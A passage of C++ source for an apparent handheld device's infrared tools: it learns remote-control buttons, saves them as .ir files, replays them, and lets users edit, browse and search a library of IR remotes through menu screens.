    std::mutex mu;
    bool have_capture{false};
    tools::ir::Signal capture;               // last scanned, not yet named
    std::vector<tools::ir::Signal> buttons;  // named buttons for the remote so far
};

IrLearnState& ir_learn_state() {
    static IrLearnState s;
    return s;
}

std::string ir_sanitize_name(const std::string& in) {
    std::string name = trim(in);
    for (char& c : name) {
        if (std::isspace(static_cast<unsigned char>(c)) || c == '/' || c == '\\') c = '_';
    }
    return name;
}

std::string ir_signal_desc(const tools::ir::Signal& s) {
    if (s.protocol == "NEC" || s.type == "parsed")
        return sfmt("NEC 0x%X/0x%X", static_cast<unsigned>(s.address), static_cast<unsigned>(s.command));
    return sfmt(trn("RAW %zu edge", "RAW %zu edges", s.raw_us.size()), s.raw_us.size());
}

// One-signal clipboard for copy/cut/paste between remotes.
struct IrSigClip {
    bool has{false};
    tools::ir::Signal sig;
};
IrSigClip& ir_sig_clip() {
    static IrSigClip c;
    return c;
}

Worker ir_learn_worker();  // defined below; reused by Use's "rescan button".

std::string ir_entry_label(const tools::ir::Entry& e) {
    return sfmt("%s  0x%X/0x%X", shorten(e.name, 18).c_str(), static_cast<unsigned>(e.address),
                static_cast<unsigned>(e.command));
}

void ir_send_entry(VM& vm, const tools::ir::Entry& e) {
    const auto r = platform::send_nec_packet(e.address, e.command);
    nav_info(vm, r.ok ? sfmt(tr("Sent %s"), e.name.c_str()) : ("Send failed: " + r.error));
}

std::vector<std::string> ir_split_pipe(const std::string& s) {
    std::vector<std::string> v;
    size_t p = 0;
    for (;;) {
        const auto q = s.find('|', p);
        if (q == std::string::npos) {
            v.push_back(s.substr(p));
            break;
        }
        v.push_back(s.substr(p, q - p));
        p = q + 1;
    }
    return v;
}

// IR Use: browse the remotes saved by Learn (*.ir) and replay buttons, with a
// Tab context menu to edit them (copy/cut/paste, rename/rescan/delete a button,
// rename/delete the remote). Also lists legacy remotes.txt buttons for quick send.
Screen make_ir_use(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::IrUse;
    const std::string dir = tools::ir::ir_dir();
    auto path_of = [&](const std::string& file) { return (fs::path(dir) / file).string(); };
    auto load = [&](const std::string& file, std::vector<tools::ir::Signal>& sig, std::string& err) {
        return tools::ir::load_signals_file(path_of(file), sig, err);
    };
    auto save = [&](const std::string& file, const std::vector<tools::ir::Signal>& sig, std::string& err) {
        return tools::ir::save_signals_file(path_of(file), sig, err);
    };
    const auto a = ir_split_pipe(st.arg);
    const std::string file = a.empty() ? std::string() : a[0];
    const int idx = a.size() > 1 ? std::atoi(a[1].c_str()) : -1;

    // --- edit operations (mutate, then re-open the remote) ---
    if (st.name == "copy" || st.name == "cut") {
        std::vector<tools::ir::Signal> sig;
        std::string err;
        if (load(file, sig, err) && idx >= 0 && idx < static_cast<int>(sig.size())) {
            ir_sig_clip() = {true, sig[static_cast<size_t>(idx)]};
            if (st.name == "cut") {
                sig.erase(sig.begin() + idx);
                save(file, sig, err);
            }
        }
        return make_ir_use(vm, assets, Stage{"open", file});  // replaced immediately by nav above
    }
    if (st.name == "paste") {
        std::vector<tools::ir::Signal> sig;
        std::string err;
        if (load(file, sig, err) && ir_sig_clip().has) {
            sig.push_back(ir_sig_clip().sig);
            save(file, sig, err);
        }
        return make_ir_use(vm, assets, Stage{"open", file});
    }
    if (st.name == "delbtn") {
        std::vector<tools::ir::Signal> sig;
        std::string err;
        if (load(file, sig, err) && idx >= 0 && idx < static_cast<int>(sig.size())) {
            sig.erase(sig.begin() + idx);
            save(file, sig, err);
        }
        return make_ir_use(vm, assets, Stage{"open", file});
    }
    if (st.name == "renbtn") {
        std::vector<tools::ir::Signal> sig;
        std::string err;
        std::string cur;
        if (load(file, sig, err) && idx >= 0 && idx < static_cast<int>(sig.size()))
            cur = sig[static_cast<size_t>(idx)].name;
        return make_prompt(vm, assets, tr("Button name"), tr("rename button (no spaces)"), cur,
                           [&vm, id, file, idx](const std::string& v) {
                               nav(vm, id, "dorenbtn", file + "|" + std::to_string(idx) + "|" + ir_sanitize_name(v));
                           });
    }
    if (st.name == "dorenbtn") {
        const std::string newname = a.size() > 2 ? a[2] : "";
        std::vector<tools::ir::Signal> sig;
        std::string err;
        if (load(file, sig, err) && idx >= 0 && idx < static_cast<int>(sig.size()) && !newname.empty()) {
            sig[static_cast<size_t>(idx)].name = newname;
            save(file, sig, err);
        }
        return make_ir_use(vm, assets, Stage{"open", file});
    }
    if (st.name == "rescan") {
        return make_run(vm, assets, tr("Rescan button"), ir_learn_worker(),
                        [&vm, id, file, idx](bool cancelled) {
                            bool have = false;
                            {
                                auto& s = ir_learn_state();
                                std::lock_guard<std::mutex> lock(s.mu);
                                have = s.have_capture;
                            }
                            if (!cancelled && have) {
                                nav(vm, id, "dorescan", file + "|" + std::to_string(idx));
                                return true;
                            }
                            return false;
                        });
    }
    if (st.name == "dorescan") {
        std::vector<tools::ir::Signal> sig;
        std::string err;
        tools::ir::Signal cap;
        bool have = false;
        {
            auto& s = ir_learn_state();
            std::lock_guard<std::mutex> lock(s.mu);
            have = s.have_capture;
            cap = s.capture;
            s.have_capture = false;
        }
        if (have && load(file, sig, err) && idx >= 0 && idx < static_cast<int>(sig.size())) {
            cap.name = sig[static_cast<size_t>(idx)].name;  // keep the assigned name
            sig[static_cast<size_t>(idx)] = cap;
            save(file, sig, err);
        }
        return make_ir_use(vm, assets, Stage{"open", file});
    }
    // Add a brand-new button: scan -> name -> append to this remote.
    if (st.name == "addscan") {
        return make_run(vm, assets, tr("Scan new button"), ir_learn_worker(), [&vm, id, file](bool cancelled) {
            bool have = false;
            {
                auto& s = ir_learn_state();
                std::lock_guard<std::mutex> lock(s.mu);
                have = s.have_capture;
            }
            if (!cancelled && have) {
                nav(vm, id, "addname", file);
                return true;
            }
            return false;
        });
    }
    if (st.name == "addname") {
        return make_prompt(vm, assets, tr("Button name"), tr("name the new button (no spaces)"), "",
                           [&vm, id, file](const std::string& v) {
                               nav(vm, id, "doadd", file + "|" + ir_sanitize_name(v));
                           });
    }
    if (st.name == "doadd") {
        const std::string name = a.size() > 1 ? a[1] : "";
        std::vector<tools::ir::Signal> sig;
        std::string err;
        tools::ir::Signal cap;
        bool have = false;
        {
            auto& s = ir_learn_state();
            std::lock_guard<std::mutex> lock(s.mu);
            have = s.have_capture;
            cap = s.capture;
            s.have_capture = false;
        }
        if (have && load(file, sig, err)) {
            cap.name = name.empty() ? "button" : name;
            sig.push_back(cap);
            save(file, sig, err);
        }
        return make_ir_use(vm, assets, Stage{"open", file});
    }
    if (st.name == "renremote") {
        std::string base = file;
        if (base.size() > 3 && base.substr(base.size() - 3) == ".ir") base.resize(base.size() - 3);
        return make_prompt(vm, assets, tr("Remote name"), tr("rename remote (no spaces)"), base,
                           [&vm, id, file](const std::string& v) {
                               nav(vm, id, "dorenremote", file + "|" + ir_sanitize_name(v));
                           });
    }
    if (st.name == "dorenremote") {
        const std::string newname = a.size() > 1 ? a[1] : "";
        if (!newname.empty()) {
            std::error_code ec;
            fs::rename(path_of(file), path_of(newname + ".ir"), ec);
        }
        return make_ir_use(vm, assets, Stage{});
    }
    if (st.name == "delremote") {
        std::error_code ec;
        fs::remove(path_of(file), ec);
        return make_ir_use(vm, assets, Stage{});
    }

    // --- open one remote: buttons (Enter replays, Tab edits) ---
    if (st.name == "open") {
        std::vector<tools::ir::Signal> signals;
        std::string err;
        if (!load(file, signals, err)) return make_info(vm, assets, tr("IR Use"), err.empty() ? "Cannot load" : err);
        // Holder so a button's send action can toast on the screen (set after build).
        auto self = std::make_shared<screen::OptionsListScreen*>(nullptr);
        std::vector<MenuEntry> e;
        for (const auto& sig : signals) {
            MenuEntry me;
            me.label = shorten(sig.name, 18);           // name (accent colour)
            me.detail = ir_signal_desc(sig);            // NEC 0x../0x.. (italic, dim)
            me.icon = view::ICON_PLAY;
            me.action = [self, sig]() {
                std::vector<uint32_t> pulses;
                uint32_t hz = 38000;
                std::string serr;
                std::string msg;
                if (!tools::ir::encode_signal(sig, pulses, hz, serr)) {
                    msg = "Encode failed: " + serr;
                } else {
                    const auto r = platform::send_raw(pulses.data(), pulses.size(), hz);
                    msg = r.ok ? sfmt(tr("Sent %s"), sig.name.c_str()) : ("Send failed: " + r.error);
                }
                // Floating toast; stay in the remote's menu (no navigation).
                if (*self) (*self)->show_toast(msg);
            };
            e.push_back(std::move(me));
        }
        // Always-present "Add button" row at the bottom.
        {
            MenuEntry add;
            add.label = tr("Add button");
            add.icon = view::ICON_PLUS;
            add.action = [&vm, id, file]() { nav(vm, id, "addscan", file); };
            e.push_back(std::move(add));
        }
        const int nbtn = static_cast<int>(signals.size());
        auto scr = std::make_unique<screen::OptionsListScreen>(vm, assets, sfmt(tr("%s  (Tab=edit)"), shorten(file, 22).c_str()),
                                                              std::move(e));
        *self = scr.get();
        const bool can_paste = ir_sig_clip().has;
        scr->set_tab_menu([&vm, id, file, can_paste, nbtn](int i) -> std::vector<view::widgets::ContextAction> {
            std::vector<view::widgets::ContextAction> acts;
            if (i >= 0 && i < nbtn) {  // a button row (not the Add row)
                const std::string fi = file + "|" + std::to_string(i);
                // i18n: max 168 px at 14
                acts.push_back({tr("Copy button"), view::ICON_INFO, [&vm, id, fi]() { nav(vm, id, "copy", fi); }});
                // i18n: max 150 px at 14
                acts.push_back({tr("Cut button"), view::ICON_MINUS, [&vm, id, fi]() { nav(vm, id, "cut", fi); }, true});
                if (can_paste) {
                    // i18n: max 168 px at 14
                    acts.push_back({tr("Paste button"), view::ICON_PLUS, [&vm, id, file]() { nav(vm, id, "paste", file); }});
                }
                // i18n: max 168 px at 14
                acts.push_back({tr("Rename button"), view::ICON_PDA_NOTES, [&vm, id, fi]() { nav(vm, id, "renbtn", fi); }});
                // i18n: max 168 px at 14
                acts.push_back({tr("Rescan (keep name)"), view::ICON_CH_GPS,
                                [&vm, id, fi]() { nav(vm, id, "rescan", fi); }});
                // i18n: max 150 px at 14
                acts.push_back({tr("Delete button"), view::ICON_MINUS, [&vm, id, fi]() { nav(vm, id, "delbtn", fi); }, true});
            } else if (can_paste) {  // the Add row: still allow paste
                // i18n: max 168 px at 14
                acts.push_back({tr("Paste button"), view::ICON_PLUS, [&vm, id, file]() { nav(vm, id, "paste", file); }});
            }
            // i18n: max 168 px at 14
            acts.push_back({tr("Add button"), view::ICON_PLUS, [&vm, id, file]() { nav(vm, id, "addscan", file); }});
            // i18n: max 168 px at 14
            acts.push_back({tr("Rename remote"), view::ICON_PDA_NOTES,
                            [&vm, id, file]() { nav(vm, id, "renremote", file); }});
            // i18n: max 150 px at 14
            acts.push_back({tr("Delete remote"), view::ICON_MINUS,
                            [&vm, id, file]() { nav(vm, id, "delremote", file); }, true});
            acts.push_back(view::favorite_context_action(vm, "tool:ir_use"));
            return acts;
        });
        return scr;
    }

    // --- default: list the saved remotes (.ir only). Tab edits the selected one. ---
    std::string err;
    const auto files = tools::ir::list_learned_remotes(err);
    if (files.empty()) {
        const auto tx = platform::read_sender_info();
        return make_info_card(vm, assets, tr("IR Use"),
                              {{N_("learned"), tr("none")},
                               {N_("emitter"), tx.present ? tx.name : tx.error},
                               {N_("hint"), tr("Learn a remote first")}},
                              tx.present ? N_("empty") : N_("missing"),
                              tx.present ? view::StatusPillKind::Idle : view::StatusPillKind::Missing);
    }
    std::vector<MenuEntry> e;
    for (const auto& f : files) e.push_back(stage_entry(vm, id, shorten(f, 26), "open", f));
    auto scr = std::make_unique<screen::OptionsListScreen>(vm, assets, sfmt(tr("%s  (Tab=edit)"), tr("IR Use")), std::move(e));
    scr->set_tab_menu([&vm, id, files](int i) -> std::vector<view::widgets::ContextAction> {
        if (i < 0 || i >= static_cast<int>(files.size())) return {};
        const std::string f = files[static_cast<size_t>(i)];
        std::vector<view::widgets::ContextAction> acts;
        // i18n: max 168 px at 14
        acts.push_back({tr("Open"), view::ICON_CHECK, [&vm, id, f]() { nav(vm, id, "open", f); }});
        // i18n: max 168 px at 14
        acts.push_back({tr("Rename remote"), view::ICON_PDA_NOTES, [&vm, id, f]() { nav(vm, id, "renremote", f); }});
        // i18n: max 150 px at 14
        acts.push_back({tr("Delete remote"), view::ICON_MINUS, [&vm, id, f]() { nav(vm, id, "delremote", f); }, true});
        acts.push_back(view::favorite_context_action(vm, "tool:ir_use"));
        return acts;
    });
    return scr;
}

// Capture a single signal (NEC or raw) into the learn state, then return so the
// RunScreen's DoneFn can auto-advance to the confirm step.
Worker ir_learn_worker() {
    return [](Cancel& cancel, const Log& log, const Status& status) {
        const auto rx = platform::read_receiver_info();
        if (!rx.present) {
            log(rx.error.empty() ? "Onboard IR RX GPIO13 unavailable" : rx.error);
            return;
        }
        log(rx.name + " " + rx.path);
        platform::IrReceiverSession session;
        if (!session.start()) {
            log("start failed: " + session.last_error());
            return;
        }
        status(N_("point remote, press a button"));
        while (!cancel) {
            const auto pkt = session.poll();
            const bool raw_ok = pkt.activity && !pkt.raw_us.empty();
            if (pkt.valid || raw_ok) {
                tools::ir::Signal sig;
                sig.carrier_hz = pkt.carrier_hz ? pkt.carrier_hz : 38000;
                sig.raw_us = pkt.raw_us;
                if (pkt.valid) {
                    sig.protocol = "NEC";
                    sig.type = "parsed";
                    sig.address = pkt.address;
                    sig.command = pkt.command;
                    log(sfmt("NEC addr=0x%X cmd=0x%X", static_cast<unsigned>(pkt.address),
                             static_cast<unsigned>(pkt.command)));
                } else {
                    sig.protocol = "raw";
                    sig.type = "raw";
                    log(sfmt("raw signal, %zu edges", sig.raw_us.size()));
                }
                {
                    auto& s = ir_learn_state();
                    std::lock_guard<std::mutex> lock(s.mu);
                    s.capture = std::move(sig);
                    s.have_capture = true;
                }
                status(N_("captured"));
                session.stop();
                return;  // natural finish -> DoneFn advances to confirm
            }
            sleep_cancel(cancel, 30);
        }
        session.stop();
        log("cancelled");
    };
}

// Multi-step learn flow:
//   scan  ->  confirm (use / test / redo / discard)  ->  name button
//         ->  scan another?  ->  finish & name remote  ->  save <remote>.ir
Screen make_ir_learn(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::IrLearn;
    auto& S = ir_learn_state();

    // Scan a single button; auto-advance to confirm when a signal is captured.
    if (st.name == "listen") {
        return make_run(vm, assets, tr("Scan IR"), ir_learn_worker(), [&vm, id](bool cancelled) {
            bool have = false;
            {
                auto& s = ir_learn_state();
                std::lock_guard<std::mutex> lock(s.mu);
                have = s.have_capture;
            }
            if (!cancelled && have) {
                nav(vm, id, "confirm");
                return true;
            }
            return false;
        });
    }

    // Confirm the captured signal before naming it.
    if (st.name == "confirm") {
        tools::ir::Signal cap;
        bool have = false;
        {
            std::lock_guard<std::mutex> lock(S.mu);
            have = S.have_capture;
            cap = S.capture;
        }
        if (!have) return make_ir_learn(vm, assets, Stage{});
        auto self = std::make_shared<screen::OptionsListScreen*>(nullptr);
        std::vector<MenuEntry> e;
        e.push_back(stage_entry(vm, id, tr("Use this button > name"), "namebtn"));
        e.push_back({tr("Test (send it now)"), [self, cap]() {
                         std::vector<uint32_t> pulses;
                         uint32_t hz = 38000;
                         std::string err;
                         std::string msg;
                         if (tools::ir::encode_signal(cap, pulses, hz, err)) {
                             const auto r = platform::send_raw(pulses.data(), pulses.size(), hz);
                             msg = r.ok ? std::string(tr("Sent test")) : ("Send failed: " + r.error);
                         } else {
                             msg = "Cannot encode: " + err;
                         }
                         // Floating toast; stay on the confirm menu.
                         if (*self) (*self)->show_toast(msg);
                     }});
        e.push_back({tr("Redo scan"), [&vm, id]() {
                         auto& s = ir_learn_state();
                         {
                             std::lock_guard<std::mutex> lock(s.mu);
                             s.have_capture = false;
                         }
                         nav(vm, id, "listen");
                     }});
        e.push_back({tr("Discard"), [&vm, id]() {
                         auto& s = ir_learn_state();
                         {
                             std::lock_guard<std::mutex> lock(s.mu);
                             s.have_capture = false;
                         }
                         nav(vm, id, "");
                     }});
        auto scr = std::make_unique<screen::OptionsListScreen>(vm, assets, sfmt(tr("Captured: %s"), ir_signal_desc(cap).c_str()),
                                                              std::move(e));
        *self = scr.get();
        return scr;
    }

    // Name the captured button.
    if (st.name == "namebtn") {
        return make_prompt(vm, assets, tr("Button name"), tr("e.g. power, vol_up (no spaces)"), "",
                           [&vm, id](const std::string& v) { nav(vm, id, "addbtn", trim(v)); });
    }

    // Store the named button; then ask to scan another or finish.
    if (st.name == "addbtn") {
        const std::string name = ir_sanitize_name(st.arg);
        {
            std::lock_guard<std::mutex> lock(S.mu);
            if (S.have_capture) {
                S.capture.name = name.empty() ? "button" : name;
                S.buttons.push_back(S.capture);
                S.have_capture = false;
            }
        }
        return make_ir_learn(vm, assets, Stage{});
    }

    // Finish: name the remote.
    if (st.name == "finish") {
        return make_prompt(vm, assets, tr("Remote name"), tr("save as <name>.ir (no spaces)"), "",
                           [&vm, id](const std::string& v) { nav(vm, id, "save", trim(v)); });
    }

    // Save the collected buttons to ir_dir()/<remote>.ir.
    if (st.name == "save") {
        const std::string name = ir_sanitize_name(st.arg);
        std::vector<tools::ir::Signal> buttons;
        {
            std::lock_guard<std::mutex> lock(S.mu);
            buttons = S.buttons;
        }
        if (name.empty()) return make_info(vm, assets, tr("IR Learn"), "Name required");
        if (buttons.empty()) return make_info(vm, assets, tr("IR Learn"), "No buttons to save");
        const std::string path = (fs::path(tools::ir::ir_dir()) / (name + ".ir")).string();
        std::string err;
        if (!tools::ir::save_signals_file(path, buttons, err))
            return make_info(vm, assets, tr("IR Learn"), "Save failed: " + err);
        {
            std::lock_guard<std::mutex> lock(S.mu);
            S.buttons.clear();
            S.have_capture = false;
        }
        return make_info(vm, assets, tr("IR Learn"),
                         sfmt(trn("Saved %zu button to\n%s.ir", "Saved %zu buttons to\n%s.ir", buttons.size()),
                              buttons.size(), name.c_str()));
    }

    // Default menu. A pending capture jumps straight to confirm.
    size_t n = 0;
    bool have = false;
    {
        std::lock_guard<std::mutex> lock(S.mu);
        n = S.buttons.size();
        have = S.have_capture;
    }
    std::vector<MenuEntry> e;
    // A capture left pending (e.g. Esc'd back here) can be confirmed again.
    if (have) e.push_back(stage_entry(vm, id, tr("Confirm last scan"), "confirm"));
    e.push_back(stage_entry(vm, id, n == 0 ? tr("Scan a button") : tr("Scan another button"), "listen"));
    if (n > 0) {
        e.push_back(stage_entry(vm, id, sfmt(tr("Finish & save remote (%zu)"), n), "finish"));
        e.push_back({tr("Discard remote"), [&vm, id]() {
                         auto& s = ir_learn_state();
                         {
                             std::lock_guard<std::mutex> lock(s.mu);
                             s.buttons.clear();
                             s.have_capture = false;
                         }
                         nav(vm, id, "");
                     }});
    }
    return make_options(vm, assets, tr("IR Learn"), std::move(e));
}

std::string ir_child_rel(const std::string& rel, const std::string& name) {
    if (rel.empty()) return name;
    return rel + "/" + name;
}

struct IrStay {
    std::string rel;
    std::string title;
    bool show{false};
};

IrStay& ir_stay() {
    static IrStay stay;
    return stay;
}

void ir_send_and_stay(VM& vm, ToolId id, const std::string& rel, const tools::ir::Signal& signal) {
    std::vector<uint32_t> pulses;
    uint32_t hz = 38000;
    std::string err;
    auto& stay = ir_stay();
    stay.rel = rel;
    stay.show = true;
    if (!tools::ir::encode_signal(signal, pulses, hz, err)) {
        stay.title = shorten(err.empty() ? "Cannot send" : err, 28);
        nav(vm, id, "file", rel);
        return;
    }
    const auto r = platform::send_raw(pulses.data(), pulses.size(), hz);
    stay.title = shorten(r.ok ? sfmt(tr("Sent %s"), signal.name.c_str()) : ("Fail " + r.error), 28);
    nav(vm, id, "file", rel);
}

std::string ir_picker_arg() {
    const std::string home = home_dir();
    const std::string lib = tools::ir::library_dir();
    std::error_code ec;
    if (!lib.empty() && fs::is_directory(lib, ec)) {
        if (lib == home || lib.rfind(home + "/", 0) == 0) {
            const std::string rel = lib == home ? std::string() : lib.substr(home.size() + 1);
            return join_root_rel(home, rel);
        }
        return lib;
    }
    return home;
}

Screen make_ir_folder_picker(VM& vm, AssetManager& assets, ToolId id, const Stage& st) {
    if (st.name == "pickdir") {
        std::string root, rel;
        if (!split_root_rel(st.arg, root, rel)) return make_info(vm, assets, tr("IR library"), "Bad path");
        std::string err;
        const std::string dir = platform::resolve_under_root(root, rel, err);
        if (dir.empty() || !platform::path_is_under_root(root, dir)) {
            return make_info(vm, assets, tr("IR library"), err.empty() ? "Path rejected" : err);
        }
        std::error_code ec;
        if (!fs::is_directory(dir, ec)) return make_info(vm, assets, tr("IR library"), "Not a folder");
        std::vector<std::string> subs;
        for (const auto& de : fs::directory_iterator(dir, ec)) {
            if (ec) break;
            const std::string name = de.path().filename().string();
            if (name.empty() || name[0] == '.') continue;
            std::error_code ec2;
            if (de.is_directory(ec2)) subs.push_back(name);
        }
        std::sort(subs.begin(), subs.end(), [](const std::string& a, const std::string& b) { return lower(a) < lower(b); });
        std::vector<MenuEntry> e;
        e.push_back(stage_entry(vm, id, tr("Use this folder"), "savelib", dir));
        if (!rel.empty()) {
            e.push_back(stage_entry(vm, id, i18n::ltr("../"), "pickdir", join_root_rel(root, parent_rel(rel))));
        } else {
            e.push_back(stage_entry(vm, id, tr("Change root..."), "pick"));
        }
        for (const auto& name : subs) {
            const std::string child = rel.empty() ? name : (rel + "/" + name);
            e.push_back(stage_entry(vm, id, i18n::ltr(name + "/"), "pickdir", join_root_rel(root, child)));
        }
        return make_options(vm, assets, tr("Find library"), std::move(e));
    }
    std::vector<MenuEntry> e;
    for (const auto& root : list_mount_roots()) {
        e.push_back(stage_entry(vm, id, root, "pickdir", root));
    }
    if (e.empty()) e.push_back({tr("No folders"), [&vm]() { vm.go_back(); }});
    return make_options(vm, assets, tr("Find library"), std::move(e));
}

Screen make_ir_learned(VM& vm, AssetManager& assets, ToolId id, const std::string& file) {
    std::string err;
    if (file.empty()) {
        // List saved remotes (*.ir) plus any legacy remotes.txt buttons.
        std::vector<MenuEntry> e;
        for (const auto& f : tools::ir::list_learned_remotes(err)) {
            e.push_back(stage_entry(vm, id, shorten(f, 26), "learned", f));
        }
        std::vector<tools::ir::Entry> legacy;
        std::string lerr;
        if (tools::ir::list_all_entries(legacy, lerr)) {
            for (const auto& ent : legacy)
                e.push_back({ir_entry_label(ent), [&vm, ent]() { ir_send_entry(vm, ent); }});
        }
        if (e.empty()) e.push_back({tr("(nothing learned yet)"), [&vm]() { vm.go_back(); }});
        return make_options(vm, assets, tr("Learned remotes"), std::move(e));
    }
    // Show the buttons in one saved remote; selecting a button replays it.
    const std::string path = (fs::path(tools::ir::ir_dir()) / file).string();
    std::vector<tools::ir::Signal> signals;
    if (!tools::ir::load_signals_file(path, signals, err))
        return make_info(vm, assets, tr("Learned remotes"), err.empty() ? "Cannot load" : err);
    std::vector<MenuEntry> e;
    for (const auto& sig : signals) {
        e.push_back({shorten(sig.name, 16) + "  " + ir_signal_desc(sig), [&vm, sig]() {
                         std::vector<uint32_t> pulses;
                         uint32_t hz = 38000;
                         std::string serr;
                         if (!tools::ir::encode_signal(sig, pulses, hz, serr)) {
                             nav_info(vm, "Encode failed: " + serr);
                             return;
                         }
                         const auto r = platform::send_raw(pulses.data(), pulses.size(), hz);
                         nav_info(vm, r.ok ? sfmt(tr("Sent %s"), sig.name.c_str()) : ("Send failed: " + r.error));
                     }});
    }
    if (signals.empty()) e.push_back({tr("(empty remote)"), [&vm]() { vm.go_back(); }});
    return make_options(vm, assets, shorten(file, 24), std::move(e));
}

Screen make_ir_library_dir(VM& vm, AssetManager& assets, ToolId id, const std::string& rel) {
    std::vector<tools::ir::LibraryEntry> items;
    std::string err;
    if (!tools::ir::list_library(rel, items, err)) {
        return make_info(vm, assets, tr("IR Browse"), err.empty() ? "Cannot open library" : err);
    }
    std::vector<MenuEntry> e;
    e.push_back(stage_entry(vm, id, tr("Search"), "asksearch"));
    if (rel.empty()) {
        e.push_back(stage_entry(vm, id, tr("Change library..."), "pickdir", ir_picker_arg()));
        e.push_back(stage_entry(vm, id, tr("Learned remotes"), "learned"));
    } else {
        e.push_back(stage_entry(vm, id, i18n::ltr("../"), "dir", parent_rel(rel)));
    }
    for (const auto& item : items) {
        if (item.directory) {
            e.push_back(stage_entry(vm, id, i18n::ltr(item.name + "/"), "dir", ir_child_rel(rel, item.name)));
        } else {
            e.push_back(stage_entry(vm, id, item.name, "file", ir_child_rel(rel, item.name)));
        }
    }
    if (items.empty()) e.push_back({tr("No .ir files here"), [&vm]() { vm.go_back(); }});
    const std::string title = rel.empty() ? tr("IR library") : shorten(rel, 28);
    return make_options(vm, assets, title, std::move(e));
}

Screen make_ir_file_signals(VM& vm, AssetManager& assets, ToolId id, const std::string& rel) {
    std::vector<tools::ir::Signal> signals;
    std::string err;
    if (!tools::ir::load_library_file(rel, signals, err)) {
        return make_info(vm, assets, "IR", err.empty() ? "Cannot load" : err);
    }
    std::string title = shorten(fs::path(rel).filename().string(), 28);
    auto& stay = ir_stay();
    if (stay.show && stay.rel == rel && !stay.title.empty()) {
        title = stay.title;
        stay.show = false;
    }
    std::vector<MenuEntry> e;
    const bool fav = tools::ir::is_favorite(rel);
    e.push_back(stage_entry(vm, id, fav ? tr("Remove Favorite") : tr("Set as Favorite"), "fav", rel));
    for (const auto& signal : signals) {
        const std::string proto = signal.protocol.empty() ? signal.type : signal.protocol;
        const std::string label = shorten(signal.name, 16) + "  " + shorten(proto, 10);
        e.push_back({label, [&vm, id, rel, signal]() { ir_send_and_stay(vm, id, rel, signal); }});
    }
    if (signals.empty()) e.push_back({tr("No signals"), [&vm]() { vm.go_back(); }});
    return make_options(vm, assets, title, std::move(e));
}

struct IrSearchBox {
    std::mutex mu;
    std::string query;
    std::string error;
    std::vector<tools::ir::LibraryHit> hits;
    bool ok{false};
    bool done{false};
};

IrSearchBox& ir_search_box() {
    static IrSearchBox box;
    return box;
}

std::string ir_search_query() {
    std::lock_guard<std::mutex> lock(ir_search_box().mu);
    return ir_search_box().query;
}

// The library walk can take several seconds. Doing it while the screen is built freezes LVGL,
// and the next key (often Esc) then hits go_back() and lands on the Infrared menu.
class IrSearchWaitScreen final : public screen::KvxScreen {
public:
    IrSearchWaitScreen(VM& vm, AssetManager& assets, std::string query)
        : screen::KvxScreen(vm, assets), query_(std::move(query)) {
        {
            auto& box = ir_search_box();
            std::lock_guard<std::mutex> lock(box.mu);
            box.query = query_;
            box.error.clear();
            box.hits.clear();
            box.ok = false;
            box.done = false;
        }
        init();
    }

    ~IrSearchWaitScreen() override { shutdown_worker(); }

protected:
    void build() override {
        make_header(content(), tr("Search"));
        const auto tok = tokens();
        const lv_font_t* font = assets().load_standard_font(12);
        if (!font) font = KVX_FONT(12);

        status_ = lv_label_create(content());
        view::set_label_text(status_, tr("Scanning library"));
        lv_obj_set_style_text_color(status_, tok.ink, 0);
        lv_obj_set_style_text_font(status_, font, 0);
        lv_label_set_long_mode(status_, LV_LABEL_LONG_CLIP);
        lv_obj_set_width(status_, view::kScreenWidth - ui::px(8));
        lv_obj_align(status_, LV_ALIGN_TOP_LEFT, ui::px(4), ui::px(22));

        auto* hint = lv_label_create(content());
        view::set_label_text(hint, query_.empty() ? tr("Type a name") : query_.c_str());
        lv_obj_set_style_text_color(hint, tok.ink_dim, 0);
        lv_obj_set_style_text_font(hint, font, 0);
        lv_label_set_long_mode(hint, LV_LABEL_LONG_CLIP);
        lv_obj_set_width(hint, view::kScreenWidth - ui::px(8));
        lv_obj_align(hint, LV_ALIGN_TOP_LEFT, ui::px(4), ui::px(42));

        cancel_.store(false);
        scanned_.store(0);
        timer_ = lv_timer_create(&IrSearchWaitScreen::poll_cb, 100, this);
        worker_ = std::thread([this]() { run(); });
    }

    bool handle_key(uint32_t key) override {
        if (key == LV_KEY_ESC) {
            leave_to_library();
            return true;
        }
        return true;
    }

    std::array<view::widgets::ActionSlot, 5> nav_actions() override {
        return {{
            {view::ICON_ARROW_BACK, [this]() { leave_to_library(); }},
            {},
            {},
            {},
            {view::ICON_HOUSE, [this]() { leave_home(); }},
        }};
    }

private:
    static void poll_cb(lv_timer_t* timer) {
        auto* self = static_cast<IrSearchWaitScreen*>(lv_timer_get_user_data(timer));
        if (self) self->poll();
    }

    void run() {
        std::vector<tools::ir::LibraryHit> hits;
        std::string err;
        const bool ok = tools::ir::search_library(query_, hits, err, &cancel_, &scanned_);
        auto& box = ir_search_box();
        std::lock_guard<std::mutex> lock(box.mu);
        if (!cancel_.load(std::memory_order_relaxed)) {
            box.query = query_;
            box.hits = std::move(hits);
            box.error = std::move(err);
            box.ok = ok;
        }
        box.done = true;
    }

    void poll() {
        if (left_) return;
        if (status_) {
            const std::string text =
                sfmt("%s   %s", tr("Scanning library"), std::to_string(scanned_.load(std::memory_order_relaxed)).c_str());
            view::set_label_text(status_, text.c_str());
        }
        bool done = false;
        {
            std::lock_guard<std::mutex> lock(ir_search_box().mu);
            done = ir_search_box().done;
        }
        if (!done) return;
        left_ = true;
        if (timer_) lv_timer_pause(timer_);
        if (worker_.joinable()) worker_.join();
        nav(view_model(), ToolId::IrBrowse, "hits");
    }

    void leave_to_library() {
        if (left_) return;
        left_ = true;
        shutdown_worker();
        nav(view_model(), ToolId::IrBrowse, "dir", "");
    }

    void leave_home() {
        if (left_) return;
        left_ = true;
        shutdown_worker();
        view_model().go_home();
    }

    void shutdown_worker() {
        cancel_.store(true, std::memory_order_relaxed);
        if (timer_) {
            lv_timer_delete(timer_);
            timer_ = nullptr;
        }
        if (worker_.joinable()) worker_.join();
    }

    std::string query_;
    std::atomic<bool> cancel_{false};
    std::atomic<int> scanned_{0};
    std::thread worker_;
    lv_timer_t* timer_{nullptr};
    lv_obj_t* status_{nullptr};
    bool left_{false};
};

Screen make_ir_search_results(VM& vm, AssetManager& assets, ToolId id) {
    std::string query;
    std::string error;
    std::vector<tools::ir::LibraryHit> hits;
    bool ok = false;
    {
        auto& box = ir_search_box();
        std::lock_guard<std::mutex> lock(box.mu);
        query = box.query;
